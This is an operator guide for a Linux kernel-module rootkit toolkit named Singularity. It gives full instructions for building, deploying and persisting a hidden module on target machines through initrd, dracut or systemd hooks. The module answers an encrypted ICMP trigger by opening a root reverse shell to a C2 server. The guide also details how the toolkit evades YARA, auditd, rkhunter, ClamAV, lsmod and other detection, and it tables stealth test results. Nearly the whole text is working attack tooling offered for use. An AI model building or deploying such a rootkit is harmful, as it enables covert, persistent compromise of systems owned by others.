# OPERATOR GUIDE — Singularity Toolkit

Production-ready LKM rootkit toolkit: build once, deploy to any target.

## Overview

```
┌──────────────┐    ┌──────────────┐    ┌──────────────┐
│  Your machine │    │    Target     │    │   C2 Server   │
│              │    │              │    │              │
│  make release │───▶│  install.sh   │    │  c2_session.py    │
│  (build .ko,  │    │  (deploy      │    │  <C2_PORT>    │
│   blob, stager,│   │   stager+blob │    │              │
│   loader)     │    │   + cron)     │    │              │
└──────────────┘    └──────┬───────┘    └──────▲───────┘
                           │                     │
                    ICMP seq=random ──────────────┘
                    + payload "SINGTRIG"
                    → PTY root shell
```

## Prerequisites

**Build machine:**
- Linux (any distro)
- GCC
- Kernel headers for the target kernel (see Cross-Kernel Build)

**Target:**
- Linux kernel 3.10–6.12 (CentOS 7 through Ubuntu 24.04; see Cross-Kernel Compatibility table)
- Root access
- `modules_disabled = 0` (`cat /proc/sys/kernel/modules_disabled`)
- No secure boot (or module signing disabled)

**C2 server:**
- Any host reachable from target
- `python3 dist/c2_session.py --listen <C2_PORT>` (framed peer; a plain `nc` cannot complete the handshake)

## Configuration

Edit `config.mk` before building:

```makefile
C2_IP = 10.0.0.1          # C2 server IP (where reverse shell connects)
C2_PORT = 443              # C2 port (443 blends with HTTPS)
MODULE_NAME = net_core_helper  # Module name (must NOT contain "singularity")
STAGER_PATH = /var/lib/.config_helper  # Where stager binary is deployed
BLOB_PATH = /var/lib/.system_cache_data  # Where encrypted blob is deployed
```

**Critical rules:**
- `C2_IP` must be the C2 server's IP, not the target's
- `C2_PORT` must match your listener port
- `MODULE_NAME` must not contain identifiable strings
- The loader is embedded in the module (`loader_blob.h`) and never staged on disk

## Build

### Same-kernel build (target kernel = build machine kernel)

```bash
make release
```

Produces in `dist/`:
| File | Purpose |
|---|---|
| `blob.bin` | chacha20-encrypted .ko (YARA-proof) |
| `stager` | Generic blob loader (zero fingerprint) |
| `loader` | Revshell PTY agent (connects C2 on trigger) |
| `chacha_tool` | Encrypt/decrypt utility (for debugging) |
| `c2_session.py` | Framed relay peer (required for the reverse shell) |

### Cross-kernel build (target kernel ≠ build machine kernel)

**Option A: Target kernel headers installed on build machine**

```bash
# Install headers for target kernel (Debian/Ubuntu example)
apt install linux-headers-6.8.0-147-generic

# Build for that kernel
make release TARGET_KVER=6.8.0-147-generic
```

**Option B: Headers from target machine**

```bash
# On target: copy headers
tar czf /tmp/headers.tar.gz /lib/modules/$(uname -r)/build /usr/src/linux-headers-$(uname -r)

# On build machine:
mkdir -p /opt/target-headers
tar xzf headers.tar.gz -C /opt/target-headers
make release TARGET_KVER=6.8.0-147-generic KDIR=/opt/target-headers/lib/modules/6.8.0-147-generic/build
```

**Option C: Build on the target itself (simplest)**

```bash
# Copy source to target, build there
scp -r singularity/ target:/tmp/
ssh target "cd /tmp/singularity && make release"
```

## Deploy (kernel-level persistence)

```bash
# Copy release artifacts to target
scp -r singularity/ target:/tmp/

# On target (as root):
cd /tmp/singularity
sudo bash persist/install.sh dist
```

This deploys the module blob + stager using one of three persistence paths,
selected automatically by `install.sh` based on the running kernel/distro:

### Path A — initramfs-tools (Ubuntu/Debian, kernel ≥ 5.x)

Module blob + stager are injected into the initrd via a `local-bottom` hook.
The module loads on every boot **before** `switch_root`, with zero userspace
persistence (no cron, no systemd unit, no daemon).  The repacked initrd is
sanity-checked (zstream valid, blob present) before the original is replaced.

**Do NOT run `update-initramfs` on a deployed target** — it regenerates the
initrd from `/etc/initramfs-tools` and wipes the injected module.  A
post-update hook (`/etc/initramfs/post-update.d/zz-netcore`) re-injects the
blob automatically on most kernel updates, but always verify after a kernel
upgrade.

### Path B — dracut (CentOS 7, kernel 3.10)

A pre-pivot hook script is injected at `usr/lib/dracut/hooks/pre-pivot/`
(it runs the stager in a subshell, not `exec`, so dracut's pre-pivot cleanup
still runs). Dracut does not auto-rebuild; the `/etc/kernel/install.d/`
hook re-injects on kernel upgrades.

### Path C — systemd service (Ubuntu 16.04, kernel 4.4)

On kernel 4.4 targets, dracut and initramfs-tools paths are unavailable or
unreliable.  `install.sh` falls back to a systemd service unit:

- Unit name: `kmod-net-mgr.service`
- `After=sshd.service` (loads after SSH is up)
- Executes the stager + blob directly at boot from the staged paths

This is the **only persistence path that uses a systemd unit**.  All other
kernels/distros use an initrd-level mechanism with no systemd involvement.

**After any persistence path:**

The loader is embedded in the module and written to a tmpfs memfd at
trigger time. The blob and stager are staged under /var/lib/ during install
and injected into the initrd; the staged copies remain there (see the
Disk-artifacts row) until removed.

Module loads immediately via stager, and on every boot via the selected
persistence path.


## Trigger Reverse Shell

```bash
# On C2 server (framed relay peer — nc cannot complete the handshake):
export TRIGGER_SECRET=<32-char secret from config.mk>
python3 dist/c2_session.py --listen "$(awk '$1=="C2_PORT"{print $3}' config.mk)"

# From anywhere (must use target's IP as source or run on target):
sudo -E TRIGGER_SECRET=<32-char secret from config.mk> python3 scripts/trigger.py <target_ip>
```

The trigger sends ICMP echo with:
- ICMP ID: derived from `TRIGGER_SECRET` (`NCH_ICMP_ID`) and rotated
  hourly; the sequence number is random per probe.
- The ICMP ID is derived from the secret, never sent as a fixed constant.
- Payload: **chacha20-encrypted** — `[8B timestamp][12B nonce][12B ct][24B pad]`
  (56 bytes total), where the ciphertext decrypts to the build's
  `ICMP_MAGIC_PAYLOAD` magic (config.mk) + the timestamp. Requires the same
  `TRIGGER_SECRET` as the module build. The window is one-sided: the module
  accepts `ts <= now && now - ts <= 30`, so the sender's clock must not lag
  the target (send from a clock-synced machine). No plaintext signature on
  the wire.
- Sessions: the target connects back and speaks a TLS-record-shaped prefix
  (`16 03 01 ...`) followed by a nonce handshake; every frame is
  ChaCha20-encrypted with a 16-byte HMAC-SHA256 tag, and both sides exchange
  key-confirmation frames first. A wrong secret aborts the handshake, so
  the operator needs `dist/c2_session.py` (not `nc`) as the peer.

The target's kernel module intercepts this and spawns a PTY root shell that connects back to `C2_IP:C2_PORT`.

**Verify shell:**
```bash
# In the relay session (stdin is forwarded to the target PTY):
id -u        # should print 0
hostname     # target hostname
```

## Verify Deployment

Run on target:

```bash
make test
```

Tests:
1. Pattern hiding active (module armed)
2. No kernel oops
3. No auditd finit_module events
4. ICMP trigger → PTY root shell (id -u = 0)
5. No plaintext .ko on disk
6. Persistence footprint: no cron lines, loader staged, persistence hook present

Exit 0 = all pass.  For the full battery suite see **Battery Tests** below.




## Uninstall

```bash
sudo bash persist/uninstall.sh
sudo reboot
```

This removes the persistence hook (initrd repack / dracut module / systemd
unit, depending on the path that was installed), stages a clean initrd, and
removes the loader.  After reboot the module is gone and the boot chain is
clean.


**NEVER** run `update-initramfs` or `depmod -A` on a target where the
module is loaded — this causes boot hang on some systems.

## Stealth Properties

| Property | Status |
|---|---|
| YARA scan (blob) | 0/4 Elastic rules match (chacha20 encrypted) |
| YARA scan (stager) | 0 rootkit strings |
| lsmod / /proc/modules | Module hidden (self-hide) |
| /proc/kallsyms | Symbols zeroed |
| enabled_functions (ftrace) | tramp: lines filtered |
| auditd module load | Suppressed (netlink filter) |
| ksentinel (ftrace integrity monitor) | 0 violations — coexists in both load orders |
| chkrootkit / rkhunter / ClamAV | clean while armed (generic warnings only) |
| Port fingerprint | Port 443 (HTTPS-like); module blocks new binds on hidden port |
| ICMP auth | chacha20-encrypted payload + one-sided 30s timestamp window (anti-replay) |
| C2 traffic | TLS-record-shaped prefix; flow classifies as TLS |
| Loader at rest | Embedded in the module; exec'd from tmpfs (RAM) and unlinked — no loader file on the rootfs |
| Persistence at rest | initrd-embedded (kernel-level, Path A/B); systemd unit (Path C, 4.4 only); **no plaintext .ko, no cron, no daemon** |
| Disk artifacts (honest) | **4 artefacts**, not zero: repacked initrd (payload inside), `/var/lib/.cache_sys/`, `/etc/initramfs/post-update.d/zz-netcore`, and (while blocked by us) the live initrd which is now unlink-protected. No initrd backup copy is kept. |
| Initrd camouflage | dentry/read camouflage (v6 F2) DISABLED (2 host crashes); the v9 stat/fstat spoof is active and verified (C15); the write-hook sha256 substitution exists but is not asserted by the battery yet (C20 pending); size delta remains visible to FIM |
| mod_tree (v6, F3.1) | within_module → nch_self range check — VERIFIED stable; mod_tree entry removal code exists but untested (disabled) → Volatility `linux.hidden_modules` still finds it |
| Bolt-on protections | `unlink`/`unlinkat`/`rename`/`renameat2` denied for pattern paths + live initrd (unlock: derived `/var/lib/.<sha256(secret+"ul")[:8]>` via scripts/unlock.py; the legacy fixed path was removed in v8.10); bind :443 (v4+v6) → EADDRINUSE; persistence survives `update-initramfs -u` via post-update hook |
| Known leak | blob+stager are plaintext inside the initrd cpio and the ChaCha key is prefixed to the blob — offline decryption is trivial |

## Troubleshooting

**Module doesn't load at boot:**
- Check `cat /proc/sys/kernel/modules_disabled` (must be 0)
- Verify the blob is inside the initrd: `lsinitramfs /boot/initrd.img-$(uname -r) | grep system_cache`
- For dracut targets: `lsinitrd | grep system_cache`
- For systemd (4.4): `systemctl status kmod-net-mgr`
- Manually load: `dist/stager dist/blob.bin`

**ICMP trigger doesn't fire:**
- Trigger must be sent as root (raw socket) and from a clock-synced machine
- Verify `TRIGGER_SECRET` in config.mk matches the module build
- Verify source IP matches `C2_IP` in config.mk (or run trigger on target itself)
- Check the stager/blob paths (STAGER_PATH/BLOB_PATH in config.mk) and that the initrd carries the loader


**Reverse shell doesn't connect:**
- Check C2 listener is running: `python3 dist/c2_session.py --listen 443`
- Check C2_IP in config.mk matches your listener
- Check C2_PORT matches
- Note: module blocks new binds on hidden port — use a different port for testing if needed

**Build fails:**
- Check kernel headers: `ls /lib/modules/$(uname -r)/build`
- For cross-kernel: ensure TARGET_KVER headers are installed
- Check GCC version matches kernel build compiler

**Kernel panic / boot hang:**
- Do NOT run `update-initramfs` or `depmod -A` on a loaded system
- If boot fails after install: pick the previous kernel in GRUB (Advanced
  options), then run `persist/uninstall.sh` from the working kernel and
  `update-initramfs -u` / `dracut -f` to restore a clean initrd.

## File Reference

```
singularity/
├── config.mk              # Per-target configuration (edit this)
├── Makefile               # Build system (make release / make test)
├── OPERATOR.md            # This guide
├── main.c                 # Module entry point
├── modules/               # Kernel module source (incl. icmp_chacha.c)
├── ftrace/                # ftrace hooking framework
├── include/               # Headers (trigger_secret.h generated at build)
├── loader/
│   ├── loader.c           # Revshell PTY agent (TLS-shaped prefix)
│   ├── chacha20.c         # Shared cipher
│   └── chacha_tool.c      # Encrypt/decrypt tool
├── persist/
│   ├── stager.c           # Blob loader (runs from initrd)
│   ├── initrd_hook        # initrd local-bottom script (kernel persistence)
│   ├── install.sh         # Deploy: initrd repack + loader
│   └── uninstall.sh       # Restore original initrd + cleanup
├── scripts/
│   └── trigger.py         # Encrypted ICMP trigger (chacha20)
├── test/
│   ├── e2e_test.sh        # E2E validation suite
│   └── matrix/
│       └── battery.sh     # 23-assertion battery suite (C1-C19, some cells emit 2+ assertions)
└── obfuscator/            # Symbol randomizer (optional)
```


## Cross-Kernel Compatibility

| Kernel | Distro | Hook Backend | Persistence Path | Battery |
|--------|--------|-------------|-----------------|---------|
| 3.10 | CentOS 7 | kprobe | dracut (Path B) | C1-C15 (C16/C17 n/a) |
| 4.4 | Ubuntu 16.04 | kprobe | systemd kmod-net-mgr (Path C) | C1-C15 (C16/C17 n/a) |
| 5.4 | Ubuntu 20.04 | ftrace | initramfs-tools (Path A) | C1-C17 (v8.9 log) |
| 6.1 | Debian 12 | ftrace | initramfs-tools (Path A) | C1-C17 (v8.8 log) |
| 6.8 | Ubuntu 24.04 | ftrace | initramfs-tools (Path A) | C1-C19 (23/23 PASS) |
| 6.12 | (various) | ftrace | initramfs-tools (Path A) | unverified (no v9 log) |

The hook backend is selected automatically in `hook_helper.h`:
- **ftrace** (kernel ≥ 4.17): lower overhead, supports `ftrace_regs` calling convention.
- **kprobe** (kernel < 4.17): fallback; tested on 3.10 and 4.4.

The stager tries `init_module(ptr, len)` first (fixes kprobe registration on 4.4),
then falls back to `finit_module(memfd)` if that fails.


## Battery Tests

```bash
cd /tmp/singularity
bash test/matrix/battery.sh
```

Runs 23 assertions across C1–C19 (some checks emit two) against the loaded module:

| Check | What it verifies |
|-------|-----------------|
| C1 | Artifacts present (fresh dir, or module already armed from initrd) |
| C2 | Fresh `insmod` (skipped when the initrd module is already armed) |
| C3 | Module hidden from `/proc/modules` and `lsmod` |
| C4 | Module hidden from `/sys/module/` |
| C5 | `/proc/kallsyms` symbols zeroed |
| C6 | Hidden file absent from readdir, control file visible |
| C7 | `stat` ENOENT on hidden path, control stat OK |
| C8 | ICMP trigger → encrypted relay PTY, `id -u` = 0 |
| C9 | kill -59 no-privesc |
| C10 | 0 oops in dmesg |
| C11 | taint = 0 |
| C12 | tracefs readable |
| C13 | Hidden C2 port filtered from `/proc/net/tcp` and `ss`, control port visible |
| C14 | ftrace liveness, AFF plausible, `tracing_on` roundtrip |
| C15 | initrd `stat` camouflage (ino/size/ctime-ns/dev) + fstat agrees |
| C16 | `io_uring_setup` → ENOSYS while armed (n/a < 5.1) |
| C17 | Unlock token exposes artifacts, hidden again on removal |
| C18 | taint still 0 after late phases |
| C19 | Uninstall idempotency + initrd free of payload (opt-in) |

**C16 is n/a below 5.1** (io_uring absent); C17 requires the tkprobe/stat spoof
(>=4.17). All 23 assertions pass on the 6.8 cell (see
`test/matrix/6.8/battery-final-23of23.log`); persistence-loaded cells skip the
fresh-insmod check by design.

```


## Kernel 6.1 (Debian 12) — verified 2026-11-10

Toolkit v7 builds and runs on kernel 6.1.0-54-cloud-amd64 (full-feature, no OFF switches):

- `make release RELEASE_ALLOW_DEFAULT=1` → all 5 artifacts, rc=0
- insmod rc=0, self-hide at +5s (`/proc/modules` 0, taint 0, kallsyms clean)
- pattern hiding verified (ls/stat/ENOENT)
- **ICMP trigger → PTY root shell verified end-to-end** (`id -u` = 0, `PTY_OK`), 0 oops

### Unload policy (all kernels)
In-place `rmmod`/`delete_module` of the hidden module is **not supported by design**:
`free_module` unmaps the module text before any in-hook unload path can return, and every
mechanism (redirect `regs->ip`, tail-jmp, call-orig) crashed on 6.1. The supported removal
path is `persist/uninstall.sh` + reboot (v4 semantics, verified). A `delete_module` syscall
against the hidden name fails gracefully with ENOENT — no crash, module stays hidden.

### 6.1-specific fixes baked into v7
- ftrace helper: `installed` flag + `fh_install_hooks_optional()` (kernel-specific symbols like
  `ctnetlink_dump_table` may be absent; partial install is fine).
- `nch_set_ip()` version-aware IP write (6.1 ftrace_regs layout differs from pt_regs).
- reset_tainted kthread stays resident (kthread_stop safety).
- exit path mirrors init guards (no unregister of never-registered ops).
- selfdefense `hook_find_module` masks the module name only while hidden.
- ICMP spawn: UMH argv/envp in static storage; no unlink race; no double-putname.
- version guards use raw `LINUX_VERSION_CODE` numbers (396288 = 6.12, 393728 = 6.4, 394240 = 6.6).


## Privilege Escalation

The `kill -59` privilege escalation path (`become_root`) has been **removed** in v8.9.
Use the ICMP → in-memory loader route as the sole privilege escalation and access mechanism.
This eliminates the detection oracle (uid flip + process tree vanish) that `kill -59` created.
